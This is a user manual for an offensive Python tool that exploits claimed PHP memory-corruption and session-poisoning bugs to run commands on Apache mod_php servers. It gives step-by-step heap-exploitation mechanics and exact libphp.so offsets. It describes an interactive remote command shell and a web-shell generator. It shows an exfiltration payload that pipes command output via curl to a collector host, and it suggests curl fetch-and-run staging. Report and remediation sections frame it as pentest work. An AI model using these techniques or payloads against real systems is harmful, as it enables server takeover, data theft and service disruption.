# jlf-php2shell - Complete User Manual

Version: 0.2.2  
License: MIT (see `LICENSE`, `NOTICE`, `THIRD_PARTY_NOTICES.md`)  
Language: English (all code comments, CLI help, and documentation in this package are pure ASCII English)  
Runtime requirement: Python 3.9 or newer, standard library only (no pip packages required)  
Slogan: **AI Found It. AI Proves It. AI Helps Close It.** (*From AI-assisted discovery to verified proof and client-ready remediation.*)

---

## Table of Contents

1. What This Tool Does (and What It Does Not Do)
2. Startup Disclaimer Model and User Experience Flow
3. Installation and Running Options
4. Target Input Formats, Scheme Detection, and Scope Options
5. Safe Vulnerability Scanning (`scan`)
6. Harmless Impact Confirmation (`confirm`)
7. Real PHP2Shell Exploitation (`exploit` and `modphp-oom`)
8. Proof Readback Modes and `shell` Interactive / Scripted Sessions
9. Build Offsets Extraction (`offsets`) and Custom Profiles
10. Chain Plugin Listing (`chains`) and Local Proof File Generator (`shell-gen`)
11. HTTP Transport, Proxy, TLS, Headers, and Redirect Rules
12. Output Formats, Client Reports, Remediation Handoff, and Engagement SOP
13. Troubleshooting and Honest Limitations
14. Verification and Regression Test Suites
15. Architecture, Plugin Development, Branding, and Credits

---

## 1. What This Tool Does (and What It Does Not Do)

`jlf-php2shell` is a Python security assessment toolkit for security professionals performing authorized PHP vulnerability assessments, client pentests, or bug bounty work on PHP2Shell (**CVE-2026-109618** `GHSA-w8hw-w9fx-j79w` and **CVE-2026-109619** `GHSA-6wmf-4rv5-p3rp`).

Its core is **real memory-corruption exploitation** of the PHP engine OOM bailout / stale-state bugs, plus honest surface scanning, harmless nonce confirmation, and client-ready remediation reports. It contains **no built-in demo website or simulated target mode**.

### 1.1 Built-in capabilities and their proof levels

| Mode / feature | What it actually proves | What it does NOT prove |
| --- | --- | --- |
| `scan` (safe tiers) | PHP version banner compared to fix floors (`8.2.35`, `8.3.36`, `8.4.27`, `8.5.12`); session cookie / upload_progress surface signals; candidate endpoints and LFI parameters from HTML discovery. | Does NOT prove command execution, LFI exploitation, or OOM crash. |
| `scan --active-oom` | Opt-in worker crash differential signals after a bounded multipart memory-exhaustion probe (`--oom-mb`, default 2). | Crash signals can be affected by `memory_limit`, `max_input_vars`, or WAF. `same_as_baseline` is inconclusive, never "safe". |
| `confirm` | Harmless PHP code-execution nonce proof via classic session filename poisoning + application LFI (Chain A). Runs ZERO OS shell commands. | Requires `session.upload_progress.cleanup=Off`, upload_progress enabled, an LFI sink, and session path access. Not the CVE. |
| `exploit` (default `modphp-oom`) | Real CVE OOM RCE on Apache `mod_php` prefork: command executed via `zif_system` and verified through the selected proof channel (`web` output fetch, `oob` HTTP callback POST, or `blind` timing oracle). | On mismatched builds or non-mod_php SAPIs it fails closed (`rce_confirmed=False`). `blind` mode proves timing effect only, not stdout. |
| `exploit --chain session-lfi` | OS command execution via classic session poisoning + LFI, read back inside HTTP markers, followed by verified session-file self-unlink (unless `--no-cleanup`). | Requires `cleanup=Off` and LFI. Works even on patched PHP (not a CVE bypass). Never enabled by default. |
| `exploit --chain handler-mismatch` | Experimental session serializer mismatch gadget execution, only confirmed if `--expect-marker` is retrieved from `--proof-url`. | No automatic POP chain generation; requires explicit `--gadget` and `--proof-url`. |
| `shell` | Interactive terminal prompt (`jlf-rce>`) or non-interactive `-c` batch session running real `modphp-oom` commands. | Not a persistent backdoor or reverse-shell daemon; session ends when you exit. |
| `offsets` | Exact `zval_ptr_dtor` and `zif_system` ELF symbol offsets from a `libphp.so` binary or debuginfod Build ID lookup. | Offsets alone do not calibrate heap geometry for a new build. |
| `shell-gen` | Local password-protected, command-whitelisted PHP proof file on the operator's machine. | NEVER uploads or plants the file on a target. |

---

## 2. Startup Disclaimer Model and User Experience Flow

- First interactive run prints the legal/authorization disclaimer and asks `Type 'yes' (or 'y') to accept and continue:`. Accepting saves a local consent marker (`~/.config/jlf-php2shell/consent.json` or platform equivalent).
- Non-interactive runs can pass `--yes` (alias `--accept-terms`) once. Once saved, **future runs never prompt again**.
- There are **no tokens, no per-target approval codes, and no runtime permission locks**.
- If the disclaimer is declined (or omitted in a non-interactive context without prior consent), the process exits with code **3 before sending any network request to the target**.
- `--yes` records operator consent to the disclaimer only; it does not grant legal authorization to test third-party systems.

---

## 3. Installation and Running Options

### 3.1 Run directly from source (zero dependencies)
```bash
cd jlf-php2shell
python3 -m jlf_php2shell --help
python3 -m jlf_php2shell --version
```

### 3.2 Install as a CLI entry point
```bash
pip install .
jlf-php2shell --version
```

### 3.3 Network and external helper prerequisites
- Core tool: Python 3.9+ stdlib only (`socket`, `ssl`, `http.server`, `json`, `struct`, `concurrent.futures`, etc.).
- `modphp-oom` OOB proof mode embeds `curl` in the short RCE command (`curl` is present in official `php:*-apache` images and most Linux servers). If the target lacks `curl` or outbound HTTP to your collector, use `--proof-mode web` instead.
- `scan` and `session-lfi` chains use standard Python HTTP(S) clients.

---

## 4. Target Input Formats, Scheme Detection, and Scope Options

- `-u URL` / `--url URL`: repeatable single target. Accepts:
  - Full URL with path: `https://example.com:8443/index.php` (all `modphp-oom` phases POST to `/index.php`).
  - Full URL without path: `https://example.com` (defaults to `/`).
  - `IP:port` or `host:port`: e.g. `10.0.0.5:8080` (scheme auto-detected: 443 tries HTTPS, otherwise HTTP; pass explicit `https://` when in doubt).
- `-f FILE` / `--file FILE`: newline-separated target file (`-` reads stdin). Blank lines and `#` comments are skipped. Supported on `scan` and `exploit`.
- `-u` can be repeated and mixed with `-f`; URLs are normalized and duplicates (e.g. `IP:port` vs `http://IP:port/`) are removed before running. On `exploit`, `--threads N` (`1..8`, default `1`) runs targets sequentially or concurrently; each target gets its own chain session, holder sockets, random proof filenames and (in `oob` mode) its own local collector.
- **Private / loopback IP protection:** by default, RFC1918, loopback, link-local, CGNAT, and metadata (`169.254.169.254`) addresses are blocked by network policy. Pass `--allow-private` for local/authorized private-IP targets. Cloud metadata ranges remain protected against abuse.
- **Scope allowlist (optional):** `--scope scope.json` or `scope.txt` restricts all target hosts/IPs to an explicit allowlist. This is optional and never required to run the tool.

### 4.1 Exit codes explained in plain English

An **exit code** (also called return code) is an integer the program hands back to your operating system shell when it finishes. It is **not** an HTTP status code. Shell scripts and loops read it to branch on success/failure without parsing text.
- How to view it right after a command finishes:
  - bash / Kali / Linux / macOS: `echo $?`
  - PowerShell: `$LASTEXITCODE`
  - Windows CMD: `echo %ERRORLEVEL%`
- Codes returned by this tool:
  - `0` - **Success / goal achieved.** `exploit`: at least one target has `rce_confirmed=True`. `shell`: every command confirmed and no unverified leftover file. `scan`: positive/vulnerable verdicts found. `chains` / `offsets` / `shell-gen` / `examples`: produced output normally.
  - `1` - **Normal negative / not confirmed (NOT a software crash).** `exploit` ran cleanly and honestly reported `rce_confirmed=False`. Check the JSON `status` field to know WHY:
    - `PREREQ_NOT_MET`: target does not meet prerequisites (wrong PHP build geometry vs profile, not Apache `mod_php` prefork such as FPM or `cli-server`, `upload_progress=Off`, patched PHP, or OOM leak did not reproduce).
    - `FAILED`: runtime/transport/policy stop. If `details` mentions private/loopback IP, you forgot `--allow-private` (`attempts: 0` means nothing was sent to the target).
    - `LIKELY_EXECUTED`: blind timing-only oracle median matched (multi-sample); command stdout was NOT verified and `rce_confirmed` is `False` by design. Exit `1` is intentional so blind timing can never be mistaken for verified RCE (`summary.likely_only` counts these separately).
    - `UNVERIFIED`: A1/B1 infoleak succeeded, but stage-3 command output was not verified (commonly `--web-dir` not writable or `--fetch-base` wrong; switch to `--proof-mode oob`).
    For `shell`, exit `1` means at least one command failed or a web proof temp file could not be verified removed (residual path printed). Rule of thumb: clean summary lines with no Python `Traceback` means the tool worked as designed.
  - `2` - **Input / argument error** (unknown flag, missing `-u`, invalid profile name, invalid URL, command wrapper >200 bytes; for `scan`, inconclusive verdicts also map here).
  - `3` - **Startup disclaimer not accepted** (first non-interactive run without `--yes`, or you answered anything other than `y`/`yes`). Fix: run once with `--yes` or answer `y`.
  - `4` - **Scope / network policy stopped the run** before chains (e.g. `--scope` allowlist precheck refusal on `scan`). Note: on `exploit`, private-IP blocks caught per-target are returned as `status=FAILED` with exit `1` (see `1` above).
  - `130` - **Interrupted by operator** (Ctrl+C); cleanup handlers close holders and listeners.

### 4.2 Instant scenario cheat sheet: `examples` subcommand

`python3 -m jlf_php2shell examples` prints **45+ complete copy-paste commands** organized by scenario (single IP:port, custom PHP subpath, Docker web mode, OOB callback, interactive/batch shell, bulk lists, stdin piping, `scan`, `confirm`, legacy chains, `offsets`, `shell-gen`), plus proof-mode selection rules, a common-failure-to-fix table, and the full exit-code guide. It runs **immediately without any disclaimer consent prompt** and sends zero network traffic. Every command line inside `examples` and every subcommand `--help` epilog is automatically verified by unit tests to pass `argparse` parsing cleanly.

---

## 5. Safe Vulnerability Scanning (`scan`)

`scan` is the default triage mode and does **not** exploit by default.

Key flags:
- `--threads N` (default `10`), `--delay SECONDS` (default `0.0`), `--timeout SECONDS` (default `10.0`).
- `-p / --path PATH` (repeatable path to test; default includes `/`).
- `--no-discovery` skips link/form attack-point discovery; otherwise `--discovery-max` (default `30`) caps discovered endpoints and `--discovery-posts` (default `8`) caps POST probes.
- `--session-marker-check` sends a unique session marker cookie probe.
- `--active-oom` enables the opt-in memory-exhaustion differential probe (`--oom-mb` default `2`, bounded).
- `--resume` / `--resume-max-age-hours` / `--save-db` / `--quiet` for large list runs and SQLite caching (`--db`, default `jlf-php2shell.sqlite3`).
- Output flags (shared with `confirm`/`exploit`): `--json`, `--json-out FILE`, `--csv-out FILE`, `--html-out FILE`, `--audit-log FILE`.

Examples:
```bash
python3 -m jlf_php2shell scan -u https://client.example -u 203.0.113.10:8080 --html-out report.html --json-out report.json
python3 -m jlf_php2shell scan -f urls.txt --threads 20 --json > results.ndjson
```

---

## 6. Harmless Impact Confirmation (`confirm`)

`confirm` proves **PHP code execution** (not OS command execution) using the classic `session.upload_progress` filename session-poisoning + LFI technique (Chain A). It writes a unique random PHP expression that echoes a matching nonce pair into the LFI output. It sends **no OS commands** and triggers **no OOM**.

Key flags:
- `--lfi-url URL` (repeatable; use `{path}` or `FUZZ` placeholder for session file path) or `--lfi-param NAME` on the target URL.
- `--session-dir DIR` (repeatable candidate session save paths; sensible defaults included).
- `--upload-url URL` (writer endpoint without `session_start()` can be supplied; discovery finds candidates by default unless `--no-discovery`).
- `--max-templates N` (default `50`), `--deadline SECONDS` (default `90.0`), `--max-requests N` (default `250`), `--threads N` (default `1`).

Example:
```bash
python3 -m jlf_php2shell confirm -u https://target.example/view.php --lfi-param page --json
```

When prerequisites are missing (for example `session.upload_progress.cleanup=On`, PHP's default), `confirm` exits with code `1` and reports `NOT_CONFIRMED` / `PREREQ_NOT_MET`. That is honest behavior, not a tool crash.

---

## 7. Real PHP2Shell Exploitation (`exploit` and `modphp-oom`)

### 7.1 Default chain: `modphp-oom`
`exploit` runs `modphp-oom` by default:
- `--chain {modphp-oom,session-lfi,handler-mismatch}` - default `modphp-oom`.
- `-c / --command CMD` - OS command to execute (default: `id`).
- `--deadline SECONDS` (default `180.0`) and `--max-requests N` (default `800`) bound the chain budget. Budget exhaustion aborts cleanly with a failed result (never a false positive).

### 7.2 `modphp-oom` specific flags
- `--profile NAME` - built-in profile name (default: `official-8.4.26-apache-trixie-amd64`).
- `--profile-file FILE` - JSON file containing a single profile object or `{"profiles": {"name": {...}}}` dictionary. Use with `--profile NAME` when the file holds multiple profiles.
- `--hold-settle-s S` - worker-pinning settle seconds after opening holder sockets (default `0` = auto: `12s` when `workers>=50`, scaled down for tiny pools). Why: official Apache prefork defaults `StartServers=5` and spawns additional workers gradually (takes ~10-12s for all 150 workers to spawn and accept 149 holders). Starting A1 before all holders are accepted breaks cross-request pinning. Session `open()` therefore takes ~14s once on stock Apache; subsequent `shell` commands take ~4s each.
- `--workers N` - target Apache prefork `MaxRequestWorkers` (default `150`, stock Apache prefork default). When `N > 1`, the chain opens `N-1` partial-body TCP holder connections to pin other workers so all chain requests land on one worker. Use `--workers 1` for single-worker targets.
- `--oob-port PORT` - OOB mode collector fixed listen port (default `0` = random free port). Use for firewall/port-forward rules on single-target runs (`--threads 1`); omit for parallel batch targets. If `callback_url` has no port, the actual bound port is auto-appended.

### 7.2b Target preflight check and URL query handling (v0.2.2+)
- Before sending ANY OOM body, `open()` issues a normal GET to the full target URL (path + original query). If the server returns HTTP `404` or `410`, the chain aborts immediately (`attempts=0`, `diagnostics.oom_sent=false`) with an explicit `Preflight HTTP 404` message: **zero OOM payloads are sent**. This exists because official `php:*-apache` Docker images ship an EMPTY `/var/www/html` with NO `index.php` - on such URLs Apache returns 404 before invoking `mod_php`, so `upload_progress` never runs.
- Original URL query strings are preserved across A1/B1/A2/B2 (`index.php?route=upload` stays intact; A1 appends its extra parameters with `&`, so quote URLs containing `?` in bash).

### 7.3 What happens on the wire (pure HTTP, no LFI, `cleanup=On` OK)
1. **A1 OOM (`build_a1_body`):** ~1.06 MB chunked multipart body with deeply nested fields (depth 64, width 90, 860 nested empties), fillers, and a 4000-byte `PHP_SESSION_UPLOAD_PROGRESS` value. Memory exhaustion during session upload progress cleanup leaves `PS(id)` dangling while the prefork worker survives.
2. **B1 OOB leak (`build_b1_leak_body`):** ~33.1 MB chunked multipart body (`Transfer-Encoding: chunked` bypasses `post_max_size` Content-Length early rejection). Sprays fake `zend_string` headers with `fake_len = 0xC8000` and reclaims the freed slot so the `Set-Cookie: PHPSESSID` header contains out-of-bounds heap bytes. `parse_cookie_leak` decodes the cookie and derives:
   - `libphp_base = most_common_ptr - dtor_offset`
   - `main_candidates` from 2 MiB-aligned pointer buckets (filtering the `libphp` bucket and the dominant session-ID bucket, choosing buckets with count near `main_bucket_count` = 87 and `lib - main` delta inside `[delta_min, delta_max]`).
3. **A2 OOM (`build_a2_body`):** ~279 KB Content-Length POST (115 small fillers + 880 nested empty file fields) leaves `PS(http_session_vars)` dangling.
4. **B2 trigger (`build_b2_body` + `build_fake_ht`):** sprays fake `zend_reference` structs pointing to `S = main_base + s_off` and a 384-byte fake `zend_array` whose `pDestructor = zif_system`. At request shutdown `zif_system(command)` executes.

### 7.4 Examples
Remote target with a writable web directory mapped to a URL (recommended for production-like authorized tests):
```bash
python3 -m jlf_php2shell exploit \
  -u https://client.example.com/index.php \
  -c 'id; hostname' \
  --proof-mode web \
  --web-dir /var/www/html/uploads \
  --fetch-base https://client.example.com/uploads \
  --html-out rce-report.html --json-out rce.json --yes
```

Local Docker-mapped Apache target on `127.0.0.1` (pass `--allow-private`):
```bash
python3 -m jlf_php2shell exploit \
  -u 127.0.0.1:8080/index.php --allow-private \
  -c 'id' \
  --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:8080/out \
  --yes
```

---

## 8. Proof Readback Modes and `shell` Interactive / Scripted Sessions

### 8.1 `--proof-mode` options
`--proof-mode {auto,web,oob,blind}` (default `auto`):
- `auto`: resolves to `web` if `--web-dir` or `--fetch-url` is given; otherwise `oob` if the target IP is loopback; otherwise `blind`.
- `web`:
  - `--web-dir ABS_PATH` - absolute path on the target filesystem writable by the Apache user and mapped to a web-accessible URL. Must match `^/[A-Za-z0-9_./-]+$` and contain no `..`.
  - `--fetch-base URL_PREFIX` - public URL prefix corresponding to `--web-dir` (e.g. `https://target/uploads`). Tool appends the generated filename (`jlf_<hex10>.txt`).
  - Alternatively `--fetch-url EXACT_URL` can specify a fixed verification URL path when using a fixed mapping.
  - Sequence per command: execute `(<cmd>) > <file> 2>&1` -> HTTP GET file URL -> run `rm -f <file>` via RCE -> HTTP GET again -> verify `status != 200 or body != previous_body`. Cleanup status is recorded in JSON under `cleanup.verified_removed`.
- `oob`:
  - Built-in `_OobCollector` (`ThreadingHTTPServer`) binds on `--oob-bind` (default `127.0.0.1` for loopback target, else `0.0.0.0`) on an ephemeral free port.
  - Payload: `(<cmd>) 2>&1|curl -s -m 12 --data-binary @- http://<collector_host>:<port>/cb/<token>` (or `--callback-url` base - if `callback_url` has no explicit port, the collector's actual bound port is auto-appended).
  - Command succeeds when the collector receives a POST body on the exact session token path before timeout. No file is ever written on the target.
- `blind`:
  - `--sleep-s SECONDS` (default `4`, clamped `1..15`).
  - Multi-sample median oracle: fires 3 control `true` trials (cached per session) plus 5 sleep trials `(<cmd>) >/dev/null 2>&1;sleep <sleep_s>`. Requires >=4 of 5 sleep trials to exceed `max(median_control, 0.5) + sleep_s * 0.6` AND `median_sleep >= median_control + sleep_s * 0.75` (rejects single jitter spikes).
  - Even when timing passes, result is **`status="LIKELY_EXECUTED"`, `rce_confirmed=False`** (`timing_verified=True`, `proof_method="blind_timing_oracle"`, median durations included). `exploit` exits `1` on `LIKELY_EXECUTED` **by design** so scripts never confuse blind timing with verified RCE; `summary.likely_only` counts these separately. Use `web` or `oob` for `rce_confirmed=True` and exit `0`.

### 8.2 `shell` subcommand (interactive or scripted)
`shell` opens one `ModPhpOomShell` session (`open()` runs A1/B1 leak once to learn `libphp_base`, `zif_system`, and candidate `S` addresses, then reuses that leak info for subsequent commands in the same session):

- Interactive (omit `-c` and `--json`):
  ```bash
  python3 -m jlf_php2shell shell -u http://10.0.0.5:8080/index.php --allow-private \
    --proof-mode web --web-dir /var/www/html/uploads --fetch-base http://10.0.0.5:8080/uploads
  ```
  At the `jlf-rce>` prompt type any command. Built-in prompt commands: `help`, `exit`, `quit`, or Ctrl+D/Ctrl+C closes all holders and the collector cleanly. If any web-mode cleanup could not be verified removed, `shell` warns you and exits with code `1`.

- Batch / non-interactive (`-c` repeatable, or `--json`):
  ```bash
  python3 -m jlf_php2shell shell -u http://127.0.0.1:8080/index.php --allow-private \
    -c 'id' -c 'uname -a' -c 'whoami' --json
  ```
  Batch `--json` output is newline-delimited JSON (NDJSON: one JSON object per line, one per command) (`command`, `ok`, `status`, `rce_confirmed`, `proof`, `mode`, `cleanup`, `libphp_base`, `duration_s`).

Honest note on `shell` semantics: this is **command-by-command RCE**, not a single persistent interactive bash process. State (`cd`, `export VAR=...`) does not persist between separate commands unless you combine them in one command line (`cd /tmp && pwd`). Worker processes may respawn after a firing crash, but prefork children inherit ASLR layout from the same Apache parent so leaked addresses remain valid.

---

## 9. Build Offsets Extraction (`offsets`) and Custom Profiles

### 9.1 Built-in verified profile
`official-8.4.26-apache-trixie-amd64`:
- Target binary: official Docker `php:8.4.26-apache` (trixie, amd64) `libphp.so`.
- SHA-256: `51663cf883b1223436d4c99f31dd0225735ea5573665e4242621eee7f4ee679c`
- GNU Build ID: `a534a5c4a890b378ef6c227590627d531eafa8ce`
- `dtor_offset` (`zval_ptr_dtor`): `0x65EB60`
- `zif_offset` (`zif_system`): `0x465370` (`zif_passthru` is `0x465380`)
- Geometry: `s_off = 0xF8398`, `main_bucket_count = 87`, `fake_len = 0xC8000`, `delta_min = 0x1A00000`, `delta_max = 0x1F00000`, pointer range `[0x7F0000000000, 0x7FFFFFFFFFFF]`, default `leak_spec` for `memory_limit = 128M`.

### 9.2 `offsets` command usage
```bash
# Print extracted symbol offsets (JSON) from a local libphp.so (works even if stripped):
python3 -m jlf_php2shell offsets --libphp /path/to/libphp.so

# Fetch debuginfo via GNU Build ID from debuginfod and save a profile JSON template:
python3 -m jlf_php2shell offsets \
  --build-id a534a5c4a890b378ef6c227590627d531eafa8ce \
  --emit-profile my-custom-8.4.26 \
  --php-version 8.4.26 \
  --out profile.json
```
Flags: mutually exclusive required `--libphp FILE` OR `--build-id HEX`; `--debuginfod-url` (default `https://debuginfod.debian.net`); `--out FILE` writes JSON with `0600` permissions.

`offsets` parser notes:
- Reads ELF64 section headers, `.dynsym`/`.symtab`, and executable `.text` ranges in pure Python.
- When symbols are stripped, locates `zif_system` via the `zend_function` internal handler entry table signature (`zif_system` is immediately followed by `zif_passthru` in the table, and `system` string sits adjacent to `passthru` string in `.rodata`).
- `--emit-profile` populates `dtor_offset` and `zif_offset` and fills other geometry fields from the 8.4.26 128M template, including a `calibration_note` field. **You must still calibrate `s_off` and `leak_spec` on the target build's heap layout.** Passing a mismatched profile fails closed at B1 leak parsing (`PREREQ_NOT_MET`), never fake RCE.

---

## 10. Chain Plugin Listing (`chains`) and Local Proof File Generator (`shell-gen`)

### 10.1 `chains`
```bash
python3 -m jlf_php2shell chains --yes
```
Prints JSON metadata for built-in chains (`modphp-oom`, `session-lfi`, `handler-mismatch`): name, description, prerequisites, whether it requires LFI or cleanup=Off, and verification status.

### 10.2 `shell-gen`
Generates a **local-only** password-protected, command-whitelisted PHP proof file for authorized manual placement workflows (never uploads anything):
- `-o / --out PATH` (default writes into current directory with a non-obvious random filename; do not use on unauthorized hosts).
- `--password PASS` (randomly generated if omitted and printed once to operator).
- `--ttl-hours H` (default `24.0` expiry timestamp embedded in PHP logic).
- `--allow-command CMD` (repeatable whitelist of exact allowed command strings).
- `--author NAME` (default `jlf-php2shell`).

---

## 11. HTTP Transport, Proxy, TLS, Headers, and Redirect Rules

- Standard HTTP client options (`scan`, `confirm`, `session-lfi`, discovery, web-mode GET fetches):
  - `--proxy http://[user:pass@]host:port` - HTTP proxy.
  - `-k / --insecure` - disable TLS certificate verification (self-signed certs on authorized test targets).
  - `--header 'Key: Value'` (repeatable) and `--user-agent STRING` - custom headers (note: `modphp-oom` raw-socket POSTs construct their own minimal `Host`/`Content-Type`/`Content-Length` or `Transfer-Encoding` headers to control exact wire format; do not override `Content-Length` via `--header`).
  - `--follow-redirects` - follow same-host redirects only (refuses cross-host redirects and HTTPS-to-HTTP downgrade).
- **Raw-socket OOM transport (`modphp-oom` A1/B1/A2/B2 and holder sockets):**
  - Connects directly to `connect_ip:port` resolved by `resolve_and_check` (network policy enforced). TLS uses `ssl.create_default_context()` (respects `-k`) with `server_hostname` SNI set to target host.
  - `--proxy` is **not** supported on these raw sockets (tunnelling pre-RINIT chunked OOM and half-open worker-pinning connections through an HTTP proxy would corrupt stream alignment). Run from a host with direct TCP reachability to the target.
  - Handles early connection close (`ConnectionResetError`, `BrokenPipeError`, short read / 0-byte reply) without crashing, because OOM bailout or post-B2 segfault can close the socket early.
- Timeouts: `--timeout` (default `10.0` seconds) bounds individual request socket operations; overall chain runs also respect `--deadline`.

---

## 12. Output Formats, Client Reports, Remediation Handoff, and Engagement SOP

### 12.1 Evidence schema
Chain results (`ChainResult`) serialize to JSON fields including:
- `chain`, `status` (`RCE_CONFIRMED`, `PREREQ_NOT_MET`, `NOT_CONFIRMED`, `FAILED`), `rce_confirmed` (strict boolean - only `True` when proof was verified by the chain's proof method).
- `command`, `proof` (returned stdout in `web`/`oob` mode, or explicit timing-oracle note in `blind` mode), `proof_method` / `mode`.
- `cleanup` object: for `modphp-oom` web mode, `verified_removed` plus temp filename; for `session-lfi`, verified session file self-unlink status.
- `diagnostics` / `details` (leak base addresses, attempts, profile name, failure reason on negative results).

### 12.2 HTML / CSV / JSON deliverables and audit trail
- `--html-out report.html` produces a standalone self-contained HTML report with executive summary, affected URLs, chain evidence, cleanup verification state, and a client-facing remediation block.
- `--json-out` / `--csv-out` export machine and spreadsheet formats; `--json` prints JSON to stdout for pipelines (keep `--yes` set or consent pre-saved).
- `--audit-log path.jsonl` appends structured JSONL audit events (startup consent, chain attempts, results, cleanup outcomes) for client engagement traceability.

### 12.3 Client remediation section content
Reports guide clients to:
1. Upgrade to PHP **8.2.35, 8.3.36, 8.4.27, or 8.5.12+** (or distribution packages with backported commit `01a40e89fb`) and restart Apache/php-fpm so all workers reload.
2. Verify the fix: re-run `exploit` on the upgraded build - patched engines use unwind/femalloc cleanup and must fail closed (`rce_confirmed=False`).
3. Treat `session.upload_progress.enabled=Off` and ingress request-size limits as **partial hardening only** (note: `modphp-oom` A2 relies on upload progress pre-RINIT handling, so disabling upload_progress hardens that path; however `cleanup=On` and `post_max_size` alone do **not** fix the engine bug).

Recommended engagement SOP:
1. `scan` target URLs (safe, no OOM) to triage banners and surfaces.
2. Confirm authorization scope in writing (especially for `modphp-oom`, which crashes individual workers).
3. Run `exploit` (default `modphp-oom`) with `web` or `oob` proof mode to obtain real `uid=` output and verified cleanup; use `confirm` only when you specifically want non-OS harmless nonce proof on `cleanup=Off`+LFI setups.
4. Attach HTML report + JSON evidence + cleanup status, have client patch, then re-test to close the loop ("AI Helps Close It").

---

## 13. Troubleshooting and Honest Limitations

| Symptom | Likely cause | What to do |
| --- | --- | --- |
| Exit code `3` immediately, 0 requests sent | Startup disclaimer not yet accepted in non-interactive mode | Re-run once with `--yes` (or run an interactive command and type `y`). |
| Exit code `4` / policy error mentioning private IP | Target resolves to `127.0.0.1`, RFC1918, or link-local IP without `--allow-private` | Add `--allow-private` (and optional `--scope` allowlist for engagement hygiene). |
| `Preflight HTTP 404` in details, `attempts=0`, instant exit 1 | Target URL does not exist on target (official `php:*-apache` has an EMPTY `/var/www/html`); zero OOM sent | Mount/create a real `index.php` in target docroot (mount host dir containing `index.php` at `/var/www/html`) or pass an existing `.php` URL. |
| `PREREQ_NOT_MET` / B1 leak returned no heap pointers or offset mismatch | Target is not Apache `mod_php` prefork (e.g. PHP-FPM or `php -S`), or PHP build / `memory_limit` differs from profile geometry, or patched PHP (`>= 8.2.35` etc.), or `upload_progress` disabled | Confirm SAPI is `apache2handler` prefork and exact PHP build matches profile (`libphp.so` sha256). For custom builds calibrate a profile. Do not claim RCE on mismatch. |
| `ValueError: command too long` (limit 200 bytes) | `modphp-oom` fake `zend_string` carrier holds max 200 bytes for the wrapped command | Shorten command or stage via a short `curl` fetch-and-run one-liner under 200 bytes (in authorized scope). |
| `web` mode `rce_confirmed=False` or fetch 404, but OOB works | `--web-dir` is not writable by Apache user, or `--fetch-base` does not map to `--web-dir` (common with Docker volume mounts or open_basedir) | Check target directory writability and URL mapping; verify `--fetch-base` GET returns the uploaded file. Temp files use mode 0644 from Apache. |
| `oob` mode times out on Docker container target with loopback URL | Container's `127.0.0.1` is its own network namespace, not your host's collector | Use `--proof-mode web` with a shared/mapped directory, or `--proof-mode oob --callback-url http://<host-LAN-IP>:<port>/cb` (and ensure `--oob-bind 0.0.0.0` / firewall allows it). |
| `blind` mode says `rce_confirmed=True` but `proof` is a note | Timing oracle verified sleep delay only | Expected: `blind` never fabricates stdout. Switch to `web` or `oob` if you need stdout readback. |
| High failure rate on high-traffic multi-worker pool | Foreign requests hitting workers outside your holder-pinned worker; heavy traffic perturbs heap | Re-run during low-traffic window, increase `--max-requests`/`--deadline` modestly (chain auto-retries up to `--retries` default 4 internally), or verify against matching staging replica. |

Hard boundaries to remember:
- SAPI: **Apache `mod_php` prefork only** for `modphp-oom`. Not FPM, not `cli-server`.
- Build specificity: default profile matches **official `php:8.4.26-apache` trixie amd64 at stock 128M `memory_limit`**. Other PHP versions (even other 8.4.x patches or Debian's `libphp8.2.so` on 8.2.32) have different offsets and heap layouts.
- Proxy: raw-socket OOM requests bypass `--proxy`.

---

## 14. Verification and Regression Test Suites

All tests in this package run against **real PHP runtimes** (no mocked exploitation responses in live verification scripts).

1. Offline unit tests (42 tests, run anywhere without PHP installed):
   ```bash
   python3 -m unittest discover -s tests -v
   ```
2. Live real-CVE `modphp-oom` verification (requires an authorized target running official `php:8.4.26-apache`):
   - Docker example:
     ```bash
     # Official php:*-apache ships EMPTY /var/www/html, so create index.php and mount the whole docroot
     mkdir -p /tmp/jlf-p2s-web/out
     printf '<?php echo "OK\n"; ?>\n' > /tmp/jlf-p2s-web/index.php
     chmod 777 /tmp/jlf-p2s-web/out
     docker run -d --name jlf-p2s -p 127.0.0.1:18126:80 \
     -v /tmp/jlf-p2s-web:/var/www/html:rw \
       php:8.4.26-apache \
       /bin/sh -c 'cp /usr/local/etc/php/php.ini-production /usr/local/etc/php/php.ini && exec apache2-foreground'
     python3 scripts/verify_modphp_rce.py \
       --url http://127.0.0.1:18126/index.php --allow-private \
       --workers 150 --proof-mode web \
       --web-dir /var/www/html/out --fetch-base http://127.0.0.1:18126/out
     ```
   - Runs 6 checks: policy blocks private target without `--allow-private`, positive `exploit` via `run_exploits`, and a `ModPhpOomShell` 3-command sequence (verifying real `uid=` / marker output and web cleanup removal where applicable). Exits `0` only if all 6 pass.
   - Also supports `--proof-mode oob` (same-namespace targets). For `--proof-mode blind`, harness expects multi-sample `status=LIKELY_EXECUTED` with `rce_confirmed=False` (timing-only, never `rce_confirmed=True`).
3. Classic `session-lfi` regression (21 checks, requires local `php` CLI binary):
   ```bash
   python3 scripts/verify_session_lfi.py
   ```
   Serves `examples/session_test_fixtures/` on loopback ports using `php -S` and tests explicit `--chain session-lfi` plus negative controls (`cleanup=On`, `upload_progress=Off`, patched-header fixture, filesystem cleanliness check that no `<?php` remains in session files).
4. Cross-SAPI `session-lfi` regression (18 checks; requires local Apache `mod_php`, `php-fpm`, `cgi-fcgi`, `php -S`):
   ```bash
   python3 scripts/cross_sapi_verify.py
   ```
5. Recorded run outputs from our build verification are in `VERIFICATION_RESULTS.txt` and methodology notes in `docs/VERIFICATION.md`.

---

## 15. Architecture, Plugin Development, Branding, and Credits

### 15.1 Repository layout
```
jlf_php2shell/
  __init__.py          version 0.2.2, SLOGAN, SLOGAN_SUB
  cli.py               subcommands: scan, confirm, exploit, chains, shell-gen, shell, examples, offsets
  runner.py            budgeted chain runner, command wiring, cleanup handling
  netpolicy.py         IP scope / SSRF / private-address policy enforcement
  offsets.py           pure-Python ELF64 offset extractor + profile JSON emitter
  report.py            HTML/CSV/JSON report builders and remediation text
  chains/
    __init__.py        BUILTIN_CHAINS registry (modphp-oom default in CLI)
    base.py            BaseChain, ChainContext, ChainResult, budgets
    modphp_oom.py      clean-room MIT A1/B1/A2/B2 real OOM RCE chain, ModPhpOomShell, _OobCollector
    session_lfi.py     classic Chain A session poisoning + LFI (explicit --chain only)
    handler_mismatch.py experimental handler mismatch plugin
tests/                 42 unit tests (no lab tests)
scripts/
  verify_modphp_rce.py live real-CVE verification harness
